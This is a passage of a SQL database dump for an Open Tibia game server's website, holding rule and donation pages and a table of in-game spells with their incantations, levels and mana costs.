automatic.\r\n\r\n3. Statements: - (Action: Warning then banishment)\r\na) It is not accepted to talk badly about someone\'s religious believes. Doing that can lead to banishment.\r\nb) We will not tolerate any kind of racism/sexism/homophobia on this server. You are entitled to your own opinions but keep them to yourself. This will lead to banishment.\r\nc) Disclosing personal data of other players will lead to banishment. This server is hosted in EU and will abide by GDPR regulations. \r\nd) Statements that support, incite or imply a violation of the rules will lead to banishment.\r\ne) Statements that advertise other servers will lead to banishment.\r\nNOTE: Statements part applied on general talks not individuals.\r\n\r\n4. Gamemasters: - (Action: Warning then banishment)\r\na) Threatening a gamemaster because of his or her actions or position as a gamemaster.\r\nb) Pretending to be a gamemaster or to have influence on the decisions of a gamemaster.\r\nc) Intentionally giving wrong or misleading information to a gamemaster concerning his or her investigations or making false reports about rule violations.\r\n\r\n5. Donations: - (Action: Banishment for 1 year)\r\n- You are donating to support the game server; we are not selling items.\r\n- Donations are non-refundable.\r\n- Players who falsely refund donations risk banishment of their accounts.\r\n- All in-game transactions are logged to the account.\r\n\r\n- Any Trading with real money or other currencies than Evolisca Points & In-game currency will result in character deletion.\r\n\r\nA violation of the EvoliscaOT Game Rules may lead to temporary banishment of characters and accounts. In severe cases removal or modification of character skills, attributes and belongings, as well as the permanent removal of accounts without any compensation may be considered. The sanction is based on the seriousness of the rule violation and the previous record of the player. It is determined by the gamemaster imposing the banishment.\r\nNOTE: If you break rules more than 1 time, it will lead to banishment for longer duration.\r\n\r\nThese rules may be changed at any time. All changes will be announced on the official website.', 0, 1, 0, 0, 1, 0),
(14, 'terms', 'Donation Terms and Agreements', '<h1 style=\"text-align: center;\"><span style=\"color: #ff0000;\">Donation Terms and Agreements</span></h1>\r\n<ul>\r\n<li style=\"text-align: left;\">All income obtained from donations are directly applied to the maintenance and improvements of Evolisca. The game is free and is maintained by the donations of some players.</li>\r\n<li style=\"text-align: left;\">When you make a donation, you will receive premium points as a thank you gift to be used in-game.</li>\r\n<li style=\"text-align: left;\">If you are under 18 years old, you will need to have your parents permission.</li>\r\n<li style=\"text-align: left;\">You are not allowed to donate with money that does not belong to you.</li>\r\n<li style=\"text-align: left;\">We reserve the right to make changes in-game whenever we want.</li>\r\n<li style=\"text-align: left;\">We reserve the right to modify any of the donation items.</li>\r\n<li style=\"text-align: left;\">We reserve the right to reset the game whenever we want.</li>\r\n<li style=\"text-align: left;\">By donating, you agree and aware about all of Violating Evolisca Game Rules may lead to banishment. </li>\r\n<li style=\"text-align: left;\">By donating, you are aware that you are not buying but donating to support the game and as a form of gratification, we will add the premium points to your account.</li>\r\n<li style=\"text-align: left;\">Points will be awarded instantly after confirmation of the payment to the donors account.</li>\r\n<li style=\"text-align: left;\">Donations are non refundable.</li>\r\n<li style=\"text-align: left;\">We reserve the right to change the terms and agreements whenever we want. The changes will be announced on the official website.</li>\r\n<li style=\"text-align: left;\"><strong>By donating, it means you agree all of the previous terms and agreements.</strong></li>\r\n</ul>', 0, 1, 0, 1, 1, 0),
(31, 'binance', 'Crypto Binance Donation', '<p style=\"text-align: center;\"><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://download.logo.wine/logo/Binance/Binance-Logo.wine.png\" alt=\"\" width=\"311\" height=\"207\" /><strong><span style=\"color: #f3d191; font-family: arial, sans-serif; font-size: medium; background-color: #1c1c1c;\">The points</span></strong><span style=\"color: #f3d191; font-family: arial, sans-serif; font-size: medium; background-color: #1c1c1c;\"> <strong>p</strong></span><strong><span style=\"color: #f3d191; font-family: arial, sans-serif; font-size: medium; background-color: #1c1c1c;\">rices:</span></strong></p>\r\n<ul style=\"transition-duration: 0.2s; margin: 0px; padding: 0px; color: #f3d191; font-family: arial, sans-serif; font-size: medium; text-align: center;\">\r\n<li>5.82 USD (for 780 Evolisca premium points)</li>\r\n<li>17.46 USD (for 2700 Evolisca premium points)</li>\r\n<li>34.92 USD (for 5400 Evolisca premium points)</li>\r\n<li>58.19 USD (for 9000 Evolisca premium points)</li>\r\n<li>116.39 USD (for 18000 Evolisca premium points)</li>\r\n<li>174.58 USD (for 27000 Evolisca premium points)</li>\r\n<li>232.78 USD (for 38400 Evolisca premium points)</li>\r\n<li style=\"transition-duration: 0.2s; list-style: none;\"><br /><br /></li>\r\n</ul>\r\n<p style=\"text-align: center;\">To make a <strong>donation</strong> through binance you how to follow these steps:</p>\r\n<p style=\"text-align: center;\">1) Make the payment from any binance account to this account <strong>BinanceID</strong>: <span style=\"color: #0000ee;\"><strong><u>71153958</u></strong></span><br />or scan the <strong>QR code</strong>:</p>\r\n<p style=\"text-align: center;\"><img src=\"https://i.ibb.co/dnbbGsh/IMG-8069.png\" width=\"155\" height=\"154\" /><br />2) Put a <strong>note</strong> with your [ <strong>In-game name</strong> ]</p>\r\n<p style=\"text-align: center;\">or send message to <span style=\"color: #1aff00;\"><strong>evolisca</strong></span> on discord or send email to the same mail you made the payment to <br />[ <strong>Binance Email, In-game Name, Amount sent </strong>]</p>', 0, 1, 0, 1, 1, 0),
(32, 'vodafone', 'Vodafone Cash donation', '<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/ZaVIGZV.png\" alt=\"\" width=\"465\" height=\"166\" /></p>\r\n<p style=\"text-align: center;\"> </p>\r\n<p style=\"text-align: center;\">3lshan tdfa3 men 5lal vodafone cash, 5aleek m3 el 5twaat dy:</p>\r\n<p style=\"text-align: center;\"># klmney in-game esmy Evolisca</p>\r\n<p style=\"text-align: center;\">aw tb3tly el info dy 3ala el discord id: evolisca</p>', 0, 1, 0, 1, 1, 0);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_spells`
--

CREATE TABLE `myaac_spells` (
  `id` int(11) NOT NULL,
  `spell` varchar(255) NOT NULL DEFAULT '',
  `name` varchar(255) NOT NULL,
  `words` varchar(255) NOT NULL DEFAULT '',
  `category` tinyint(1) NOT NULL DEFAULT 0 COMMENT '1 - attack, 2 - healing, 3 - summon, 4 - supply, 5 - support',
  `type` tinyint(1) NOT NULL DEFAULT 0 COMMENT '1 - instant, 2 - conjure, 3 - rune',
  `level` int(11) NOT NULL DEFAULT 0,
  `maglevel` int(11) NOT NULL DEFAULT 0,
  `mana` int(11) NOT NULL DEFAULT 0,
  `soul` tinyint(4) NOT NULL DEFAULT 0,
  `conjure_id` int(11) NOT NULL DEFAULT 0,
  `conjure_count` tinyint(4) NOT NULL DEFAULT 0,
  `reagent` int(11) NOT NULL DEFAULT 0,
  `item_id` int(11) NOT NULL DEFAULT 0,
  `premium` tinyint(1) NOT NULL DEFAULT 0,
  `vocations` varchar(100) NOT NULL DEFAULT '',
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_spells`
--

INSERT INTO `myaac_spells` (`id`, `spell`, `name`, `words`, `category`, `type`, `level`, `maglevel`, `mana`, `soul`, `conjure_id`, `conjure_count`, `reagent`, `item_id`, `premium`, `vocations`, `hidden`) VALUES
(3349, '', 'Mana Burst', 'mana burst', 0, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 0),
(3350, '', 'Inflict Wound', 'utori kor', 0, 1, 40, 0, 30, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3351, '', 'Whirlwind Throw', 'exori hur', 0, 1, 28, 0, 32, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3352, '', 'Brutal Strike', 'exori ico', 0, 1, 16, 0, 24, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3353, '', 'Super Whirlwind Throw', 'exori gran hur', 0, 1, 300, 0, 400, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3354, '', 'Annihilation', 'exori gran ico', 0, 1, 700, 0, 600, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3355, '', 'Ultra Annihilation', 'exori ultra ico', 0, 1, 1300, 0, 1000, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3356, '', 'Advanced Power Throw', 'Power Throw', 0, 1, 1800, 0, 1500, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3357, '', 'Holy Flash', 'utori san', 0, 1, 70, 0, 30, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3358, '', 'Ethereal Spear', 'exori con', 0, 1, 23, 0, 25, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3359, '', 'Divine Missile', 'exori san', 0, 1, 40, 0, 16, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3360, '', 'Strong Ethereal Spear', 'exori gran con', 0, 1, 300, 0, 580, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3361, '', 'ultimate Ethereal Spear', 'exori max con', 0, 1, 700, 0, 800, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3362, '', 'Ultra Ethereal Spear', 'exori gran ultra con', 0, 1, 1300, 0, 1300, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3363, '', 'Advanced Thunder Shuriken', 'Thunder Shuriken', 0, 1, 1800, 0, 1900, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3364, '', 'Death Strike', 'exori mort', 0, 1, 16, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3365, '', 'Energy Strike', 'exori vis', 0, 1, 12, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3366, '', 'Flame Strike', 'exori flam', 0, 1, 14, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3367, '', 'Ice Strike', 'exori frigo', 0, 1, 15, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3368, '', 'Terra Strike', 'exori tera', 0, 1, 13, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3369, '', 'Ignite', 'utori flam', 0, 1, 26, 0, 30, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3370, '', 'Curser', 'utori mort', 0, 1, 75, 0, 30, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3371, '', 'Electrify', 'utori vis', 0, 1, 34, 0, 30, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3372, '', 'Envenom', 'utori pox', 0, 1, 50, 0, 30, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3373, '', 'Ultimate Flame Strike', 'exori gran flam', 0, 1, 300, 0, 800, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3374, '', 'Ultimate Energy Strike', 'exori gran vis', 0, 1, 300, 0, 800, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3375, '', 'Ultimate Ice Strike', 'exori gran frigo', 0, 1, 300, 0, 800, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3376, '', 'Ultimate Terra Strike', 'exori gran tera', 0, 1, 300, 0, 800, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3377, '', 'Ultra Energy Strike', 'exori max vis', 0, 1, 700, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3378, '', 'Ultra Flame Strike', 'exori max flam', 0, 1, 700, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3379, '', 'Ultra Frigo Strike', 'exori max frigo', 0, 1, 700, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3380, '', 'Ultra Terra Strike', 'exori max tera', 0, 1, 700, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3381, '', 'Super Energy Strike', 'exori super max vis', 0, 1, 1300, 0, 1800, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3382, '', 'Super Terra Strike', 'exori super max tera', 0, 1, 1300, 0, 1800, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3383, '', 'Advanced Fire Strike', 'Fire Strike', 0, 1, 1800, 0, 2500, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3384, '', 'Advanced Ice Strike', 'Ice Strike', 0, 1, 1800, 0, 2500, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3385, '', 'Groundshaker', 'exori mas', 0, 1, 33, 0, 128, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3386, '', 'Berserk', 'exori', 0, 1, 75, 0, 190, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3387, '', 'Fierce Berserk', 'exori gran', 0, 1, 150, 0, 320, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3388, '', 'Strong Berserk', 'exori gran power', 0, 1, 500, 0, 420, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3389, '', 'Demolition Hex', 'Demolition Hex', 0, 1, 700, 0, 1000, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3390, '', 'Melee Delivery', 'Melee Delivery', 0, 1, 1100, 0, 1300, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3391, '', 'Ultra Berserk', 'Ultra Berserk', 0, 1, 1500, 0, 1800, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3392, '', 'Ultra Crusader', 'Ultra Crusader', 0, 1, 3000, 0, 2800, 0, 0, 0, 0, 0, 0, '[\"12\"]', 0),
(3393, '', 'Divine Caldera', 'exevo mas san', 0, 1, 50, 0, 150, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3394, '', 'Strong Divine Caldera', 'exevo gran mas san', 0, 1, 150, 0, 400, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3395, '', 'Rain of Vengeance', 'Rain of Vengeance', 0, 1, 500, 0, 700, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3396, '', 'Thunder Holy', 'Thunder Holy', 0, 1, 700, 0, 1500, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3397, '', 'Ultra Holy', 'Ultra Holy', 0, 1, 1100, 0, 1800, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3398, '', 'Holy Rocket', 'Holy Rocket', 0, 1, 1500, 0, 2200, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3399, '', 'Ultra Archer', 'Ultra Archer', 0, 1, 3000, 0, 3500, 0, 0, 0, 0, 0, 0, '[\"11\"]', 0),
(3400, '', 'Rage of the Skies', 'exevo gran mas vis', 0, 1, 55, 0, 600, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3401, '', 'Wrath of Nature', 'exevo gran mas tera', 0, 1, 55, 0, 600, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3402, '', 'Hells Core', 'exevo gran mas flam', 0, 1, 150, 0, 1050, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3403, '', 'Eternal Winter', 'exevo gran mas frigo', 0, 1, 150, 0, 1050, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3404, '', 'Energy Wave', 'exevo vis hur', 0, 1, 300, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3405, '', 'Ice Wave', 'exevo frigo hur', 0, 1, 300, 0, 1200, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3406, '', 'Eternal Ice', 'exevo gran ice', 0, 1, 500, 0, 1400, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3407, '', 'Eternal Fire', 'exevo gran fire', 0, 1, 500, 0, 1400, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3408, '', 'High Holy Force', 'High Holy Force', 0, 1, 700, 0, 2200, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3409, '', 'Energy Sphere', 'Energy Sphere', 0, 1, 700, 0, 2200, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3410, '', 'Hellenergy Rush', 'Hellenergy Rush', 0, 1, 1100, 0, 2000, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3411, '', 'Ice Serenity', 'Ice Serenity', 0, 1, 1100, 0, 2000, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3412, '', 'Rapid Ice', 'Rapid Ice', 0, 1, 1500, 0, 2800, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3413, '', 'Rapid Fire', 'Rapid Fire', 0, 1, 1500, 0, 2800, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3414, '', 'Ultra Wizard', 'Ultra Wizard', 0, 1, 3000, 0, 4800, 0, 0, 0, 0, 0, 0, '[\"9\"]', 0),
(3415, '', 'Ultra Priest', 'Ultra Priest', 0, 1, 3000, 0, 4800, 0, 0, 0, 0, 0, 0, '[\"10\"]', 0),
(3416, '', 'Light Healing', 'exura', 0, 1, 9, 0, 20, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\",\"3\",\"7\",\"11\"]', 0),
(3417, '', 'Wound Cleansing', 'exura ico', 0, 1, 10, 0, 32, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3418, '', 'Intense Wound Cleansing', 'exura gran ico', 0, 1, 200, 0, 320, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3419, '', 'Cure Electrification', 'exana vis', 0, 1, 22, 0, 30, 0, 0, 0, 0, 0, 0, '[]', 0),
(3420, '', 'Cure Poison', 'exana pox', 0, 1, 10, 0, 30, 0, 0, 0, 0, 0, 0, '[]', 0),
(3421, '', 'Cure Burning', 'exana flam', 0, 1, 30, 0, 30, 0, 0, 0, 0, 0, 0, '[]', 0),
(3422, '', 'Cure Curse', 'exana mort', 0, 1, 80, 0, 40, 0, 0, 0, 0, 0, 0, '[]', 0),
(3423, '', 'Cure Bleeding', 'exana kor', 0, 1, 45, 0, 30, 0, 0, 0, 0, 0, 0, '[]', 0),
(3424, '', 'Cure Water', 'exana water', 0, 1, 100, 0, 50, 0, 0, 0, 0, 0, 0, '[]', 0),
(3425, '', 'Divine Healing', 'exura san', 0, 1, 35, 0, 128, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3426, '', 'Salvation', 'exura gran san', 0, 1, 200, 0, 450, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3427, '', 'Intense Healing', 'exura gran', 0, 1, 20, 0, 70, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\",\"3\",\"7\",\"11\"]', 0),
(3428, '', 'Ultimate Healing', 'exura vita', 0, 1, 30, 0, 160, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3429, '', 'Heal Friend', 'exura sio', 0, 1, 18, 0, 140, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3430, '', 'Mass Healing', 'exura gran mas res', 0, 1, 36, 0, 150, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3431, '', 'Find Person', 'exiva', 0, 1, 1, 0, 20, 0, 0, 0, 0, 0, 0, '[]', 0),
(3432, '', 'Magic Rope', 'exani tera', 0, 1, 9, 0, 20, 0, 0, 0, 0, 0, 0, '[]', 0),
(3433, '', 'Levitate', 'exani hur', 0, 1, 12, 0, 50, 0, 0, 0, 0, 0, 0, '[]', 0),
(3434, '', 'Great Light', 'utevo gran lux', 0, 1, 13, 0, 60, 0, 0, 0, 0, 0, 0, '[]', 0),
(3435, '', 'Magic Shield', 'utamo vita', 0, 1, 14, 0, 50, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\",\"3\",\"7\",\"11\"]', 0),
(3436, '', 'Haste', 'utani hur', 0, 1, 14, 0, 60, 0, 0, 0, 0, 0, 0, '[]', 0),
(3437, '', 'Challenge', 'exeta res', 0, 1, 20, 0, 24, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3438, '', 'Super Challenge', 'exeta atio res', 0, 1, 600, 0, 100, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3439, '', 'Strong Haste', 'utani gran hur', 0, 1, 20, 0, 100, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3440, '', 'Sharpshooter', 'utito tempo san', 0, 1, 200, 0, 400, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3441, '', 'Protector', 'utamo tempo', 0, 1, 200, 0, 200, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3442, '', 'Blood Rage', 'utito tempo', 0, 1, 200, 0, 200, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3443, '', 'Swift Foot', 'utamo tempo san', 0, 1, 55, 0, 120, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3444, '', 'Charge', 'utani tempo hur', 0, 1, 55, 0, 100, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3445, '', 'Magic Rage', 'utito magic', 0, 1, 200, 0, 1000, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\",\"2\",\"6\",\"10\"]', 0),
(3446, '', 'Train Party', 'utito mas sio', 0, 1, 800, 0, 240, 0, 0, 0, 0, 0, 0, '[\"4\",\"8\",\"12\"]', 0),
(3447, '', 'Protect Party', 'utamo mas sio', 0, 1, 800, 0, 360, 0, 0, 0, 0, 0, 0, '[\"3\",\"7\",\"11\"]', 0),
(3448, '', 'Heal Party', 'utura mas sio', 0, 1, 800, 0, 600, 0, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3449, '', 'Enchant Party', 'utori mas sio', 0, 1, 800, 0, 600, 0, 0, 0, 0, 0, 0, '[\"1\",\"5\",\"9\"]', 0),
(3450, '', 'Food', 'exevo pan', 0, 1, 14, 0, 120, 1, 0, 0, 0, 0, 0, '[\"2\",\"6\",\"10\"]', 0),
(3451, '', 'Fury', 'fury', 0, 1, 2500, 0, 1900, 0, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3452, '', 'Wizardy Strike', 'Wizardy Strike', 0, 1, 2500, 0, 3200, 0, 0, 0, 0, 0, 0, '[\"5\",\"9\"]', 0),
(3453, '', 'Priest Strike', 'Priest Strike', 0, 1, 2500, 0, 3200, 0, 0, 0, 0, 0, 0, '[\"6\",\"10\"]', 0),
(3454, '', 'Javelin Throw', 'javelin throw', 0, 1, 2500, 0, 2500, 0, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3455, '', 'Defensive Stance', 'Defensive Stance', 0, 1, 820, 0, 500, 5, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3456, '', 'Concentration', 'Concentration', 0, 1, 820, 0, 1000, 5, 0, 0, 0, 0, 0, '[\"5\",\"9\",\"6\",\"10\"]', 0),
(3457, '', 'Hand of Protection', 'Hand of Protection', 0, 1, 300, 0, 125, 5, 0, 0, 0, 0, 0, '[\"8\",\"12\"]', 0),
(3458, '', 'Frenzy', 'Frenzy', 0, 1, 820, 0, 750, 5, 0, 0, 0, 0, 0, '[\"7\",\"11\"]', 0),
(3459, '', 'boss doom', 'doom_doom', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3460, '', 'boss stun', 'stun_stun', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3461, '', 'omrafir summon', 'omrafir_summon', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3462, '', 'omrafir wave', 'omrafir_wave', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3463, '', 'omrafir beam', 'omrafir_beam', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3464, '', 'omrafir healing', 'omrafir_healing', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3465, '', 'king zelos beam', 'king_zelos_beam', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3466, '', 'silencer skill reducer', 'silencer skill reducer', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3467, '', 'feversleep skill reducer', 'feversleep skill reducer', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3468, '', 'shock head skill reducer 2', 'shock head skill reducer 2', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3469, '', 'shock head skill reducer 1', 'shock head skill reducer 1', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3470, '', 'ranged_stun_stone', 'ranged_stun_stone', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3471, '', 'serpent_attack', 'serpent_attack', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3472, '', 'bloodhoof_attack', 'bloodhoof_attack', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3473, '', 'water_elemental_move', 'water_elemental_move', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3474, '', 'Labirint_Kick', 'Labirint_Kick', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3475, '', 'ancient_burst', 'ancient_burst', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3476, '', 'big_foot_spell', 'big_foot_spell', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3477, '', 'bomberman', 'bomberman', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3478, '', 'pinguin_attack', 'pinguin_attack', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3479, '', 'pinguin_effects', 'pinguin_effects', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3480, '', 'pinguin_runner', 'pinguin_runner', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3481, '', 'pinguin_teleport', 'pinguin_teleport', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3482, '', 'frostbite_leviathan_tp', 'frostbite_leviathan_tp', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3483, '', 'snorlax summon', 'snorlax_summon', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3484, '', 'arctic_plant', 'arctic_plant', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3485, '', 'terramite_earthquake', 'terramite_earthquake', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3486, '', 'mage_healing', 'mage_healing', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3487, '', 'archer_healing', 'archer_healing', 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, '[]', 1),
(3488, '', 'Poison Field Rune', '', 0, 3, 1, 0, 0, 0, 0, 0, 0, 2285, 0, '[]', 0),
(3489, '', 'Poison Bomb Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2286, 0, '[]', 0),
(3490, '', 'Poison Wall Rune', '', 0, 3, 1, 5, 0, 0, 0, 0, 0, 2289, 0, '[]', 0),
(3491, '', 'Fire Field Rune', '', 0, 3, 1, 0, 0, 0, 0, 0, 0, 2301, 0, '[]', 0),
(3492, '', 'Firebomb Rune', '', 0, 3, 1, 5, 0, 0, 0, 0, 0, 2305, 0, '[]', 0),
(3493, '', 'Fire Wall Rune', '', 0, 3, 1, 6, 0, 0, 0, 0, 0, 2303, 0, '[]', 0),
(3494, '', 'Soulfire Rune', '', 0, 3, 1, 7, 0, 0, 0, 0, 0, 2308, 0, '[]', 0),
(3495, '', 'Fireball Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2302, 0, '[]', 0),
(3496, '', 'Great Fireball Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2304, 0, '[]', 0),
(3497, '', 'Energy Field Rune', '', 0, 3, 1, 3, 0, 0, 0, 0, 0, 2277, 0, '[]', 0),
(3498, '', 'Energybomb Rune', '', 0, 3, 1, 10, 0, 0, 0, 0, 0, 2262, 0, '[]', 0),
(3499, '', 'Energy Wall Rune', '', 0, 3, 1, 9, 0, 0, 0, 0, 0, 2279, 0, '[]', 0),
